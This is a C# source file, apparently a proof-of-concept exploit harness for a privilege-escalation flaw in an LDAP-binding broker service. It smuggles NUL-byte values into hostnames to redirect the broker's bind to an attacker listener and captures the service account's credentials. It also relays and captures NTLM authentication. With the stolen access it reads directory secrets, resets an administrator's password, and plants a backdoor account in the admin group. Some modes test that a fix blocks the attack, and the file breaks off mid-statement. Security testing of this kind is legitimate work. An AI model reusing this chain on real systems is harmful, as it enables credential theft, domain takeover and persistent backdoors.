using System.DirectoryServices.Protocols;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Text;
using System.Text.Json;

namespace Eop439R3;

public sealed class ClientRunner
{
    private readonly ClientConfig _cfg;
    private readonly string _logPath;
    private readonly object _logSync = new();
    private readonly Dictionary<string, int> _totals = new(StringComparer.Ordinal);

    public ClientRunner(ClientConfig cfg, string logPath) { _cfg = cfg; _logPath = logPath; }

    private void Add(string key, bool ok)
    {
        lock (_logSync)
        {
            if (ok) { _totals.TryGetValue(key, out int v); _totals[key] = v + 1; }
            else { _totals.TryGetValue(key + "_FAIL", out int f); _totals[key + "_FAIL"] = f + 1; }
        }
    }

    private void Write(string line)
    {
        lock (_logSync)
        {
            try { File.AppendAllText(_logPath, line + "\n", Encoding.UTF8); } catch { }
        }
    }

    private void WriteSummary(int rounds)
    {
        Write($"SUMMARY rounds={rounds}");
        foreach (var kv in _totals.OrderBy(k => k.Key, StringComparer.Ordinal))
            Write($"SUMMARY {kv.Key}={kv.Value}");
    }

    private static string Hash(string? secret)
    {
        if (string.IsNullOrEmpty(secret)) return "";
        return Convert.ToHexString(SHA256.HashData(Encoding.UTF8.GetBytes(secret)));
    }

    private void LogIdentity()
    {
        string identity = "unknown";
        bool isAdmin = false, isSystem = false;
        try
        {
            using var wi = WindowsIdentity.GetCurrent();
            identity = wi.Name;
            isSystem = wi.IsSystem;
            isAdmin = new WindowsPrincipal(wi).IsInRole(WindowsBuiltInRole.Administrator);
        }
        catch (Exception ex) { identity = "unknown:" + ex.GetType().Name; }
        Write($"CLIENT_START identity={identity} isAdmin={isAdmin} isSystem={isSystem}");
    }

    private BrokerResponse CallBroker(string host)
    {
        try
        {
            using var client = new System.Net.Sockets.TcpClient();
            client.Connect(_cfg.BrokerHost, _cfg.BrokerPort);
            using var stream = client.GetStream();
            stream.ReadTimeout = 180000;
            stream.WriteTimeout = 10000;
            using var writer = new StreamWriter(stream, new UTF8Encoding(false), 4096, true) { AutoFlush = true };
            using var reader = new StreamReader(stream, Encoding.UTF8, false, 4096, true);
            writer.WriteLine(JsonSerializer.Serialize(new BrokerRequest { Op = "bind", Host = host }));
            string? line = reader.ReadLine();
            if (line == null) return new BrokerResponse { Ok = false, Stage = "no-response" };
            return JsonSerializer.Deserialize<BrokerResponse>(line) ?? new BrokerResponse { Ok = false, Stage = "bad-response" };
        }
        catch (Exception ex)
        {
            return new BrokerResponse { Ok = false, Stage = "client-error", Detail = ex.GetType().Name + ": " + ex.Message };
        }
    }

    private static bool ReadDenied(string path)
    {
        if (string.IsNullOrEmpty(path)) return false;
        try { File.ReadAllText(path); return false; }
        catch { return true; }
    }

    private LdapConnection NewConnection(bool secure)
    {
        string host = secure ? _cfg.DirectorySecureHost : _cfg.DirectoryHost;
        int port = secure ? _cfg.DirectorySecurePort : _cfg.DirectoryPort;
        var conn = new LdapConnection(new LdapDirectoryIdentifier(host, port, false, false));
        conn.AuthType = AuthType.Basic;
        conn.SessionOptions.ProtocolVersion = 3;
        conn.SessionOptions.SecureSocketLayer = secure;
        return conn;
    }

    private (bool BindOk, bool Denied, string? Secret) SearchWithCreds(string user, string password, string baseDn, string attr, bool secure = false)
    {
        try
        {
            using var conn = NewConnection(secure);
            conn.Bind(new NetworkCredential(user, password));
            try
            {
                var req = new SearchRequest(baseDn, "(objectClass=*)", SearchScope.Base, attr);
                var resp = (SearchResponse)conn.SendRequest(req);
                if (resp.Entries.Count == 0) return (true, false, null);
                var a = resp.Entries[0].Attributes[attr];
                if (a == null || a.Count == 0) return (true, false, null);
                return (true, false, a[0]?.ToString());
            }
            catch (DirectoryOperationException ex) { return (true, ex.Response?.ResultCode == ResultCode.InsufficientAccessRights, null); }
        }
        catch { return (false, false, null); }
    }

    private bool WithCreds(string user, string password, bool secure, Func<LdapConnection, bool> action)
    {
        try
        {
            using var conn = NewConnection(secure);
            conn.Bind(new NetworkCredential(user, password));
            return action(conn);
        }
        catch { return false; }
    }

    private bool AnonSearchDenied(string baseDn)
    {
        try
        {
            using var conn = NewConnection(false);
            conn.AuthType = AuthType.Anonymous;
            conn.Bind();
            var req = new SearchRequest(baseDn, "(objectClass=*)", SearchScope.Base, "secret");
            var resp = (SearchResponse)conn.SendRequest(req);
            return resp.Entries.Count == 0;
        }
        catch (DirectoryOperationException ex) { return ex.Response?.ResultCode == ResultCode.InsufficientAccessRights; }
        catch { return true; }
    }

    private bool WrongPasswordRejected(string user)
    {
        try
        {
            using var conn = NewConnection(false);
            conn.Bind(new NetworkCredential(user, "SYNTH-WRONG-" + Guid.NewGuid().ToString("N") + "!aA1"));
            return false;
        }
        catch (LdapException ex) { return ex.ErrorCode == 49; }
        catch (DirectoryOperationException) { return true; }
    }

    private bool AnonModifyDenied(string groupDn, string memberDn)
    {
        try
        {
            using var conn = NewConnection(false);
            conn.AuthType = AuthType.Anonymous;
            conn.Bind();
            conn.SendRequest(new ModifyRequest(groupDn, DirectoryAttributeOperation.Add, "member", memberDn));
            return false;
        }
        catch (DirectoryOperationException ex) { return ex.Response?.ResultCode == ResultCode.InsufficientAccessRights; }
        catch { return true; }
    }

    public int RunMain(int rounds, string tag, bool portFree = false)
    {
        LogIdentity();
        int ldapPort = portFree ? _cfg.DefaultLdapPort : _cfg.SimpleLdapPort;
        string attackHost = portFree ? _cfg.AttackHostDefault : _cfg.AttackHostSimple;
        using var attacker = new CaptureListener(_cfg.AttackerListenIp, ldapPort);
        using var legit = new CaptureListener(_cfg.LegitListenIp, ldapPort);
        attacker.Start();
        legit.Start();
        Thread.Sleep(250);
        Write($"LISTENERS mode={(portFree ? "defaultport" : "explicitport")} attacker={_cfg.AttackerListenIp}:{ldapPort} legit={_cfg.LegitListenIp}:{ldapPort}");
        var state = new ClientState();
        string adminNewPw = "SynthAdmin-" + Guid.NewGuid().ToString("N") + "!aA1";

        for (int i = 1; i <= rounds; i++)
        {
            string rt = $"i{i}";
            while (attacker.TryDequeue(out _)) { }
            int a0 = attacker.Connections, l0 = legit.Connections, ac0 = attacker.CaptureCount;
            var safe = CallBroker(_cfg.AllowedHost);
            bool legitHit = legit.WaitForConnection(l0, 8000);
            Thread.Sleep(120);
            bool safeAttackerNoHit = attacker.Connections == a0 && attacker.CaptureCount == ac0;
            Add("SAFE_REACHED_LEGIT", legitHit);
            Add("SAFE_ATTACKER_NO_HIT", safeAttackerNoHit);
            Write($"ROUND {rt} SAFE guardPassed={safe.GuardPassed} stage={safe.Stage} legitHit={legitHit} attackerHits={attacker.Connections - a0}");

            int a1 = attacker.Connections, l1 = legit.Connections, cap1 = attacker.CaptureCount;
            var atk = CallBroker(attackHost);
            bool atkHit = attacker.WaitForConnection(a1, 8000);
            BindCapture? cap = null;
            var sw = System.Diagnostics.Stopwatch.StartNew();
            while (sw.ElapsedMilliseconds < 5000 && attacker.CaptureCount <= cap1) Thread.Sleep(20);
            if (attacker.CaptureCount > cap1) attacker.TryDequeue(out cap);
            Thread.Sleep(120);
            bool captured = cap != null && !string.IsNullOrEmpty(cap.User) && !string.IsNullOrEmpty(cap.Password);
            bool svcUserCaptured = cap != null && cap.User.Contains("svc-ldap", StringComparison.OrdinalIgnoreCase);
            Add("ATTACK_GUARD_PASSED", atk.GuardPassed);
            Add("ATTACK_REACHED_ATTACKER", atkHit);
            Add("ATTACK_LEGIT_NO_HIT", legit.Connections == l1);
            Add("ATTACK_CREDENTIALS_CAPTURED", captured);
            Add("ATTACK_SVC_USER_CAPTURED", svcUserCaptured);
            Write($"ROUND {rt} ATTACK guardPassed={atk.GuardPassed} stage={atk.Stage} attackerHit={atkHit} legitHits={legit.Connections - l1} captured={captured} svcUser={svcUserCaptured} bindBytes={(cap?.Bytes ?? 0)}");
            if (cap == null || string.IsNullOrEmpty(cap.Password))
            {
                Add("ATTACK_CAPTURE_MISSING", true);
                continue;
            }
            state.CapturedUsers.Add(cap.User);
            state.CapturedPasswords.Add(cap.Password);

            int a2 = attacker.Connections, l2 = legit.Connections;
            var plain = CallBroker(portFree ? "127.0.0.1" : "127.0.0.1:" + _cfg.SimpleLdapPort);
            Thread.Sleep(100);
            Add("PLAIN_DENIED", !plain.GuardPassed && plain.Stage == "guard" && attacker.Connections == a2 && legit.Connections == l2);
            var wrong = CallBroker((portFree ? "127.0.0.1" : "127.0.0.1:" + _cfg.SimpleLdapPort) + "\u0000other.example");
            Thread.Sleep(100);
            Add("WRONG_SUFFIX_DENIED", !wrong.GuardPassed && wrong.Stage == "guard" && attacker.Connections == a2 && legit.Connections == l2);
            var prefix = CallBroker(_cfg.AllowedHost + "\u0000attacker");
            Thread.Sleep(100);
            Add("PREFIX_ALLOWED_DENIED", !prefix.GuardPassed && prefix.Stage == "guard" && attacker.Connections == a2 && legit.Connections == l2);

            Add("DIRECT_CONFIG_READ_DENIED", ReadDenied(_cfg.ProtectedBrokerConfig));
            Add("DIRECT_DIRCONFIG_READ_DENIED", ReadDenied(_cfg.ProtectedDirectoryConfig));
            Add("DIRECT_ANON_SEARCH_DENIED", AnonSearchDenied(_cfg.SecretSearchBase));
            Add("DIRECT_ANON_ADMIN_SEARCH_DENIED", AnonSearchDenied(_cfg.AdminSecretSearchBase));
            Add("DIRECT_WRONG_PW_REJECTED", WrongPasswordRejected(cap.User));

            var svc = SearchWithCreds(cap.User, cap.Password, _cfg.SecretSearchBase, "secret");
            Add("ATTACK_DIR_BIND", svc.BindOk);
            Add("ATTACK_DIR_READ_SECRET", svc.BindOk && !string.IsNullOrEmpty(svc.Secret));
            Write($"ROUND {rt} CRED_USE svcBind={svc.BindOk} svcSecretRead={!string.IsNullOrEmpty(svc.Secret)} secretLen={(svc.Secret?.Length ?? 0)} secretSha256={Hash(svc.Secret)}");

            // The captured service account is not itself a directory admin: admin-only data is denied.
            var svcAdmin = SearchWithCreds(cap.User, cap.Password, _cfg.AdminSecretSearchBase, "adminSecret");
            Add("SVC_ADMIN_SECRET_DENIED", svcAdmin.BindOk && string.IsNullOrEmpty(svcAdmin.Secret));
            Add("SVC_ADMIN_SECRET_READ", !string.IsNullOrEmpty(svcAdmin.Secret));

            // Delegated password reset of a protected directory administrator, over the secure directory
            // channel (LDAPS). One proof per runtime; the resets/reads that follow use the new password.
            bool reset = false;
            if (i == 1)
            {
                reset = WithCreds(cap.User, cap.Password, true, c =>
                {
                    c.SendRequest(new ModifyRequest(_cfg.AdminUserDn, DirectoryAttributeOperation.Replace, "userPassword", adminNewPw));
                    return true;
                });
                Add("ADMIN_PW_RESET", reset);
                Write($"ROUND {rt} ADMIN_RESET secureChannel=True ok={reset}");
            }
            var admin = SearchWithCreds(_cfg.AdminUserDn, adminNewPw, _cfg.AdminSecretSearchBase, "adminSecret");
            Add("ADMIN_BIND", admin.BindOk);
            Add("ADMIN_READ_ADMIN_SECRET", admin.BindOk && !string.IsNullOrEmpty(admin.Secret));
            Write($"ROUND {rt} ADMIN reset={reset} adminBind={admin.BindOk} adminSecretRead={!string.IsNullOrEmpty(admin.Secret)} adminSecretSha256={Hash(admin.Secret)}");

            string bdDn = $"CN=eop439r2b-{tag}-{i},CN=Users,DC=corp,DC=example";
            string bdPw = "SynthBd-" + Guid.NewGuid().ToString("N") + "!aA1";
            Add("DIRECT_ANON_WRITE_DENIED", AnonModifyDenied(_cfg.AdminGroupDn, bdDn));
            bool addOk = WithCreds(cap.User, cap.Password, false, c =>
            {
                var attrs = new DirectoryAttribute[]
                {
                    new DirectoryAttribute("objectClass", new string[] { "top", "person", "organizationalPerson", "user" }),
                    new DirectoryAttribute("cn", new string[] { "eop439r2b-" + tag + "-" + i }),
                    new DirectoryAttribute("userPassword", new string[] { bdPw })
                };
                c.SendRequest(new AddRequest(bdDn, attrs));
                return true;
            });
            Add("DIR_ADD_BACKDOOR", addOk);
            bool grantOk = WithCreds(cap.User, cap.Password, false, c =>
            {
                c.SendRequest(new ModifyRequest(_cfg.AdminGroupDn, DirectoryAttributeOperation.Add, "member", bdDn));
                return true;
            });
            Add("DIR_GRANT_DOMAIN_ADMINS", grantOk);
            var bdAdmin = SearchWithCreds(bdDn, bdPw, _cfg.AdminSecretSearchBase, "adminSecret");
            Add("BACKDOOR_BIND", bdAdmin.BindOk);
            Add("BACKDOOR_READ_ADMIN_SECRET", bdAdmin.BindOk && !string.IsNullOrEmpty(bdAdmin.Secret));
            var bdTenant = SearchWithCreds(bdDn, bdPw, _cfg.SecretSearchBase, "secret");
            Add("BACKDOOR_READ_TENANT_SECRET_NESTED", bdTenant.BindOk && !string.IsNullOrEmpty(bdTenant.Secret));
            Write($"ROUND {rt} ESCALATE add={addOk} grantDomainAdmins={grantOk} backdoorBind={bdAdmin.BindOk} adminSecretRead={!string.IsNullOrEmpty(bdAdmin.Secret)} adminSecretSha256={Hash(bdAdmin.Secret)} tenantSecretRead={!string.IsNullOrEmpty(bdTenant.Secret)} tenantSha256={Hash(bdTenant.Secret)}");

            if (addOk && grantOk && bdAdmin.BindOk)
            {
                state.BackdoorDns.Add(bdDn);
                state.BackdoorPasswords.Add(bdPw);
            }
            state.AdminDn = _cfg.AdminUserDn;
            state.AdminNewPassword = adminNewPw;
        }

        if (!string.IsNullOrEmpty(_cfg.StateFile))
            File.WriteAllText(_cfg.StateFile, JsonSerializer.Serialize(state, new JsonSerializerOptions { WriteIndented = true }));
        WriteSummary(rounds);
        return 0;
    }

    public int RunFixed(int rounds)
    {
        LogIdentity();
        using var attacker = new CaptureListener(_cfg.AttackerListenIp, _cfg.SimpleLdapPort);
        using var legit = new CaptureListener(_cfg.LegitListenIp, _cfg.SimpleLdapPort);
        attacker.Start();
        legit.Start();
        Thread.Sleep(250);
        for (int i = 1; i <= rounds; i++)
        {
            int a0 = attacker.Connections, l0 = legit.Connections;
            var atk = CallBroker(_cfg.AttackHostSimple);
            Thread.Sleep(150);
            Add("FIXED_ATTACK_DENIED", !atk.GuardPassed && atk.Stage == "guard" && attacker.Connections == a0);
            Add("FIXED_ATTACK_NO_HIT", attacker.Connections == a0);
            int a1 = attacker.Connections, l1 = legit.Connections;
            var safe = CallBroker(_cfg.AllowedHost);
            bool legitHit = legit.WaitForConnection(l1, 8000);
            Thread.Sleep(120);
            Add("FIXED_ALLOWED_LEGIT_HIT", legitHit);
            Add("FIXED_ALLOWED_ATTACKER_NO_HIT", attacker.Connections == a1);
            Write($"ROUND fixed{i} attackGuardPassed={atk.GuardPassed} attackStage={atk.Stage} allowedGuardPassed={safe.GuardPassed} legitHit={legitHit}");
        }
        WriteSummary(rounds);
        return 0;
    }

    public int RunCapture(int rounds, string tag)
    {
        LogIdentity();
        using var attacker = new CaptureListener(_cfg.AttackerListenIp, _cfg.SimpleLdapPort);
        using var legit = new CaptureListener(_cfg.LegitListenIp, _cfg.SimpleLdapPort);
        attacker.Start();
        legit.Start();
        Thread.Sleep(250);
        for (int i = 1; i <= rounds; i++)
        {
            int a0 = attacker.Connections, l0 = legit.Connections, ac0 = attacker.CaptureCount;
            var safe = CallBroker(_cfg.AllowedHost);
            bool legitHit = legit.WaitForConnection(l0, 8000);
            Thread.Sleep(80);
            Add("GUARD_ALLOWED_LEGIT_HIT", legitHit);
            Add("GUARD_ALLOWED_ATTACKER_NO_HIT", attacker.Connections == a0 && attacker.CaptureCount == ac0);
            int a1 = attacker.Connections, l1 = legit.Connections, cap1 = attacker.CaptureCount;
            var atk = CallBroker(_cfg.AttackHostSimple);
            bool atkHit = attacker.WaitForConnection(a1, 8000);
            BindCapture? cap = null;
            var sw = System.Diagnostics.Stopwatch.StartNew();
            while (sw.ElapsedMilliseconds < 5000 && attacker.CaptureCount <= cap1) Thread.Sleep(20);
            if (attacker.CaptureCount > cap1) attacker.TryDequeue(out cap);
            Thread.Sleep(80);
            Add("GUARD_ATTACK_GUARD_PASSED", atk.GuardPassed);
            Add("GUARD_ATTACK_REACHED_ATTACKER", atkHit);
            Add("GUARD_ATTACK_LEGIT_NO_HIT", legit.Connections == l1);
            Add("GUARD_ATTACK_CREDENTIALS_CAPTURED", cap != null && !string.IsNullOrEmpty(cap.Password));
            Write($"ROUND {tag}/{i} guard={atk.Guard} guardPassed={atk.GuardPassed} attackerHit={atkHit} captured={cap != null} bindBytes={(cap?.Bytes ?? 0)}");
            int a2 = attacker.Connections, l2 = legit.Connections;
            var plain = CallBroker("127.0.0.1:" + _cfg.SimpleLdapPort);
            Thread.Sleep(60);
            Add("GUARD_PLAIN_DENIED", !plain.GuardPassed && plain.Stage == "guard" && attacker.Connections == a2 && legit.Connections == l2);
            var wrong = CallBroker("127.0.0.1:" + _cfg.SimpleLdapPort + "\u0000other.example");
            Thread.Sleep(60);
            Add("GUARD_WRONG_SUFFIX_DENIED", !wrong.GuardPassed && wrong.Stage == "guard" && attacker.Connections == a2 && legit.Connections == l2);
        }
        WriteSummary(rounds);
        return 0;
    }

    public int RunSafeGuard(int rounds)
    {
        LogIdentity();
        using var attacker = new CaptureListener(_cfg.AttackerListenIp, _cfg.SimpleLdapPort);
        using var legit = new CaptureListener(_cfg.LegitListenIp, _cfg.SimpleLdapPort);
        attacker.Start();
        legit.Start();
        Thread.Sleep(250);
        for (int i = 1; i <= rounds; i++)
        {
            int a0 = attacker.Connections, l0 = legit.Connections;
            var atk = CallBroker(_cfg.AttackHostSimple);
            Thread.Sleep(150);
            Add("SAFEGUARD_ATTACK_DENIED", !atk.GuardPassed && atk.Stage == "guard" && attacker.Connections == a0 && legit.Connections == l0);
            Add("SAFEGUARD_ATTACK_NO_HIT", attacker.Connections == a0);
            int a1 = attacker.Connections, l1 = legit.Connections;
            var safe = CallBroker(_cfg.AllowedHost);
            bool legitHit = legit.WaitForConnection(l1, 8000);
            Thread.Sleep(80);
            Add("SAFEGUARD_ALLOWED_LEGIT_HIT", legitHit);
            Add("SAFEGUARD_ALLOWED_ATTACKER_NO_HIT", attacker.Connections == a1);
            Write($"ROUND safeguard{i} guard={atk.Guard} attackGuardPassed={atk.GuardPassed} attackStage={atk.Stage} allowedGuardPassed={safe.GuardPassed} allowedLegitHit={legitHit}");
        }
        WriteSummary(rounds);
        return 0;
    }

    public int RunSecure(int rounds, string tag)
    {
        LogIdentity();
        using var attacker = new NtlmListener(_cfg.AttackerListenIp, _cfg.NtlmLdapPort, true, _cfg.DirectoryHost, _cfg.DirectoryPort, _cfg.SecretSearchBase);
        using var legit = new NtlmListener(_cfg.LegitListenIp, _cfg.NtlmLdapPort, false, _cfg.DirectoryHost, _cfg.DirectoryPort, _cfg.SecretSearchBase);
        attacker.Start();
        legit.Start();
        Thread.Sleep(250);
        Write($"LISTENERS ntlm attacker={_cfg.AttackerListenIp}:{_cfg.NtlmLdapPort} legit={_cfg.LegitListenIp}:{_cfg.NtlmLdapPort}");
        for (int i = 1; i <= rounds; i++)
        {
            attacker.BeginRound(); legit.BeginRound();
            int a0 = attacker.Connections, l0 = legit.Connections, lc0 = legit.Type3Count;
            var safe = CallBroker(_cfg.AllowedHost);
            bool legitHit = legit.WaitForConnection(l0, 10000);
            bool legitType3 = legit.WaitForType3(lc0, 10000);
            Thread.Sleep(120);
            Add("SAFE_NTLM_REACHED_LEGIT", legitHit);
            Add("SAFE_NTLM_TYPE3_TO_LEGIT", legitType3);
            Add("SAFE_NTLM_ATTACKER_NO_HIT", attacker.Connections == a0);
            Write($"ROUND {tag}/{i} SAFE guardPassed={safe.GuardPassed} stage={safe.Stage} legitHit={legitHit} legitType3={legitType3} attackerHits={attacker.Connections - a0}");

            attacker.BeginRound(); legit.BeginRound();
            int a1 = attacker.Connections, l1 = legit.Connections, ra0 = attacker.RelayAuthCount, rr0 = attacker.RelayReadCount, t30 = attacker.Type3Count, svc30 = attacker.SvcType3Count;
            var atk = CallBroker(_cfg.AttackHostNtlm);
            bool atkHit = attacker.WaitForConnection(a1, 10000);
            bool relayed = attacker.WaitForRelay(ra0, rr0, 10000);
            bool type3 = attacker.WaitForType3(t30, 10000);
            Thread.Sleep(100);
            bool svcCaptured = attacker.SvcType3Count > svc30;
            string? secret = null;
            if (attacker.TryDequeueSecret(out secret)) { }
            Add("ATTACK_NTLM_GUARD_PASSED", atk.GuardPassed);
            Add("ATTACK_NTLM_REACHED_ATTACKER", atkHit);
            Add("ATTACK_NTLM_LEGIT_NO_HIT", legit.Connections == l1);
            Add("ATTACK_NTLM_TYPE3_CAPTURED", type3);
            Add("ATTACK_NTLM_SVC_USER_CAPTURED", svcCaptured);
            Add("RELAY_TARGET_AUTH", relayed);
            Add("RELAY_READ_SECRET", relayed && !string.IsNullOrEmpty(secret));
            Write($"ROUND {tag}/{i} NTLM guardPassed={atk.GuardPassed} stage={atk.Stage} attackerHit={atkHit} type3={type3} svcUser={svcCaptured} relayAuth={attacker.RelayAuthCount} relayRead={attacker.RelayReadCount} type3Total={attacker.Type3Count} secretSha256={Hash(secret)}");

            int s2 = attacker.Connections, l2 = legit.Connections;
            var plain = CallBroker("127.0.0.1:" + _cfg.NtlmLdapPort);
            Thread.Sleep(60);
            Add("PLAIN_NTLM_DENIED", !plain.GuardPassed && plain.Stage == "guard" && attacker.Connections == s2 && legit.Connections == l2);
            var wrong = CallBroker("127.0.0.1:" + _cfg.NtlmLdapPort + "\u0000other.example");
            Thread.Sleep(60);
            Add("WRONG_SUFFIX_NTLM_DENIED", !wrong.GuardPassed && wrong.Stage == "guard" && attacker.Connections == s2 && legit.Connections == l2);
            var prefix = CallBroker(_cfg.AllowedHost + "\u0000attacker");
            Thread.Sleep(60);
            Add("PREFIX_ALLOWED_NTLM_DENIED", !prefix.GuardPassed && prefix.Stage == "guard" && attacker.Connections == s2 && legit.Connections == l2);
        }
        WriteSummary(rounds);
        return 0;
    }

    public int RunMachine(int rounds, string tag)
    {
        LogIdentity();
        using var attacker = new NtlmListener(_cfg.AttackerListenIp, _cfg.MachineLdapPort, false, _cfg.DirectoryHost, _cfg.DirectoryPort, _cfg.SecretSearchBase);
        using var legit = new NtlmListener(_cfg.LegitListenIp, _cfg.MachineLdapPort, false, _cfg.DirectoryHost, _cfg.DirectoryPort, _cfg.SecretSearchBase);
        attacker.Start();
        legit.Start();
        Thread.Sleep(250);
        for (int i = 1; i <= rounds; i++)
        {
            attacker.BeginRound(); legit.BeginRound();
            int a0 = attacker.Connections, l0 = legit.Connections;
            var safe = CallBroker(_cfg.AllowedHost);
            bool legitHit = legit.WaitForConnection(l0, 10000);
            Thread.Sleep(100);
            Add("MACHINE_SAFE_REACHED_LEGIT", legitHit);
            Add("MACHINE_SAFE_ATTACKER_NO_HIT", attacker.Connections == a0);
            attacker.BeginRound(); legit.BeginRound();
            int a1 = attacker.Connections, l1 = legit.Connections, t30 = attacker.Type3Count, m30 = attacker.MachineType3Count;
            var atk = CallBroker(_cfg.AttackHostMachine);
            bool atkHit = attacker.WaitForConnection(a1, 10000);
            bool type3 = attacker.WaitForType3(t30, 10000);
            Thread.Sleep(100);
            NtlmCapture? mcap = null;
            while (attacker.TryDequeue(out NtlmCapture? c)) { if (c != null) mcap = c; }
            bool emptyIdentity = mcap != null && string.IsNullOrEmpty(mcap.User) && string.IsNullOrEmpty(mcap.Domain);
            bool computer = mcap != null && mcap.User.EndsWith("$", StringComparison.Ordinal);
            bool system = mcap != null && (mcap.User.Equals("SYSTEM", StringComparison.OrdinalIgnoreCase) || mcap.Domain.Equals("NT AUTHORITY", StringComparison.OrdinalIgnoreCase));
            Add("MACHINE_ATTACK_GUARD_PASSED", atk.GuardPassed);
            Add("MACHINE_NTLM_REACHED_ATTACKER", atkHit);
            Add("MACHINE_NTLM_LEGIT_NO_HIT", legit.Connections == l1);
            Add("MACHINE_NTLM_TYPE3_CAPTURED", type3);
            Add("MACHINE_EMPTY_IDENTITY", emptyIdentity);
            Add("MACHINE_ACCOUNT_CAPTURED", computer);
            Add("MACHINE_SYSTEM_IDENTITY_CAPTURED", system);
            Write($"ROUND {tag}/{i} MACHINE guardPassed={atk.GuardPassed} stage={atk.Stage} attackerHit={atkHit} type3={type3} ntlmUser={mcap?.User} ntlmDomain={mcap?.Domain} ntlmBytes={(mcap?.Bytes ?? 0)} ntlmHex={mcap?.Hex} machineType3={attacker.MachineType3Count} type3Total={attacker.Type3Count}");
        }
        WriteSummary(rounds);
        return 0;
    }

    public int RunVerify(int rounds, bool expectSvcFail = false)
    {
        LogIdentity();
        if (!File.Exists(_cfg.StateFile)) { Write("VERIFY_STATE_MISSING"); WriteSummary(0); return 2; }
        var state = JsonSerializer.Deserialize<ClientState>(File.ReadAllText(_cfg.StateFile)) ?? new ClientState();
        Write($"VERIFY_STATE captured={state.CapturedUsers.Count} backdoors={state.BackdoorDns.Count} adminDn={state.AdminDn}");
        for (int i = 1; i <= rounds; i++)
        {
            bool svcOk = false, svcBindOk = false, adminOk = false, bdAdminOk = false, bdTenantOk = false;
            string svcHash = "", adminHash = "", bdAdminHash = "", bdTenantHash = "";
            if (state.CapturedUsers.Count > 0 && state.CapturedPasswords.Count > 0)
            {
                var svc = SearchWithCreds(state.CapturedUsers[0], state.CapturedPasswords[0], _cfg.SecretSearchBase, "secret");
                svcBindOk = svc.BindOk;
                svcOk = svc.BindOk && !string.IsNullOrEmpty(svc.Secret);
                svcHash = Hash(svc.Secret);
            }
            if (!string.IsNullOrEmpty(state.AdminDn) && !string.IsNullOrEmpty(state.AdminNewPassword))
            {
                var admin = SearchWithCreds(state.AdminDn, state.AdminNewPassword, _cfg.AdminSecretSearchBase, "adminSecret");
                adminOk = admin.BindOk && !string.IsNullOrEmpty(admin.Secret);
                adminHash = Hash(admin.Secret);
            }
            int idx = i - 1;
            if (idx < state.BackdoorDns.Count && idx < state.BackdoorPasswords.Count)
            {
                var bdAdmin = SearchWithCreds(state.BackdoorDns[idx], state.BackdoorPasswords[idx], _cfg.AdminSecretSearchBase, "adminSecret");
                bdAdminOk = bdAdmin.BindOk && !string.IsNullOrEmpty(bdAdmin.Secret);
                bdAdminHash = Hash(bdAdmin.Secret);
                var bdTenant = SearchWithCreds(state.BackdoorDns[idx], state.BackdoorPasswords[idx], _cfg.SecretSearchBase, "secret");
                bdTenantOk = bdTenant.BindOk && !string.IsNullOrEmpty(bdTenant.Secret);
                bdTenantHash = Hash(bdTenant.Secret);
            }
            if (expectSvcFail)
            {
                Add("REMEDIATED_SVC_CRED_REJECTED", !svcBindOk);
                Add("REMEDIATED_ADMIN_READ_ADMIN_SECRET", adminOk);
                Add("REMEDIATED_BACKDOOR_READ_ADMIN_SECRET", bdAdminOk);
                Add("REMEDIATED_BACKDOOR_READ_TENANT_SECRET", bdTenantOk);
                Write($"ROUND remediation{i} svcCredBindOk={svcBindOk} svcCredRejected={!svcBindOk} adminRead={adminOk} backdoorAdminRead={bdAdminOk} backdoorTenantRead={bdTenantOk} adminSecretSha256={adminHash} bdAdminSha256={bdAdminHash} bdTenantSha256={bdTenantHash}");
            }
            else
            {
                Add("REUSE_SVC_CRED_READ", svcOk);
                Add("REUSE_ADMIN_READ_ADMIN_SECRET", adminOk);
                Add("REUSE_BACKDOOR_READ_ADMIN_SECRET", bdAdminOk);
                Add("REUSE_BACKDOOR_READ_TENANT_SECRET", bdTenantOk);
                Write($"ROUND verify{i} svcCredRead={svcOk} adminRead={adminOk} backdoorAdminRead={bdAdminOk} backdoorTenantRead={bdTenantOk} svcSecretSha256={svcHash} adminSecretSha256={adminHash} bdAdminSha256={bdAdminHash} bdTenantSha256={bdTenantHash}");
            }
        }
        WriteSummary(rounds);
        return 0;
    }

    public int RunBits()
    {
        try
        {
            var asm = typeof(System.DirectoryServices.DirectoryEntry).Assembly;
            var fi = new FileInfo(asm.Location);
            string fileSha = Convert.ToHexString(SHA256.HashData(File.ReadAllBytes(asm.Location)));
            var fvi = System.Diagnostics.FileVersionInfo.GetVersionInfo(asm.Location);
            Write($"BITS runtime={RuntimeInformation.FrameworkDescription} os={RuntimeInformation.OSDescription}");
            Write($"BITS assembly={asm.FullName} assemblyFile={asm.Location} fileVersion={fvi.FileVersion} productVersion={fvi.ProductVersion} sha256={fileSha}");
            var t = typeof(System.DirectoryServices.DirectoryEntry);
            var setter = t.GetProperty("Path")!.GetSetMethod(true);
            var methods = new List<(string, MethodInfo?)> { ("Path.set", setter) };
            foreach (var b in t.GetMethods(BindingFlags.Instance | BindingFlags.NonPublic | BindingFlags.Public).Where(m => m.Name == "Bind"))
                methods.Add(("Bind(" + string.Join(",", b.GetParameters().Select(p => p.ParameterType.Name)) + ")", b));
            foreach (var (name, method) in methods)
            {
                if (method == null) { Write($"BITS method={name} missing=True"); continue; }
                var body = method.GetMethodBody();
                var il = body?.GetILAsByteArray() ?? Array.Empty<byte>();
                var calls = ScanCalls(asm, il);
                int nulChecks = calls.Count(c => c.Equals("IndexOf", StringComparison.Ordinal) || c.Equals("IndexOfAny", StringComparison.Ordinal) || c.Equals("LastIndexOf", StringComparison.Ordinal) || c.Equals("Contains", StringComparison.Ordinal) || c.Equals("get_Chars", StringComparison.Ordinal));
                Write($"BITS method={name} ilBytes={il.Length} nulChecks={nulChecks} calls={string.Join(';', calls)}");
            }
            Type? activeds = asm.GetTypes().FirstOrDefault(ty => ty.Name == "Activeds" || ty.FullName == "Interop.Activeds");
            var ads = activeds?.GetMethods(BindingFlags.Static | BindingFlags.NonPublic | BindingFlags.Public).FirstOrDefault(m => m.Name == "ADsOpenObject");
            if (ads != null)
            {
                var attrs = string.Join(";", ads.GetCustomAttributesData().Select(a => a.AttributeType.Name + "(" + string.Join(",", a.NamedArguments.Select(n => n.MemberName + "=" + (n.TypedValue.ArgumentType.IsEnum ? (Enum.ToObject(n.TypedValue.ArgumentType, n.TypedValue.Value)?.ToString() ?? n.TypedValue.Value?.ToString() ?? "") : n.TypedValue.Value?.ToString()))) + ")"));
